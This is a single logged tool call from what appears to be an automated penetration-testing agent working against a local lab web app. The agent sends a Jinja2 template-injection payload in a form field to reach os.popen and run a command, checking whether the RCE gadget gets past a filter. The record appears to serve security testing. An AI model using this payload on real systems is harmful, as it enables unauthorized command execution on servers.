# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试request.application RCE路径是否返回302基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示该gadget可用，500表示被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if request.application.__self__._get_data_for_json.__globals__.os.popen('id').read() %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"测试request.application RCE路径是否返回302基线","identifier":"test_request_app_rce_primitive","next_movements":[]}
```

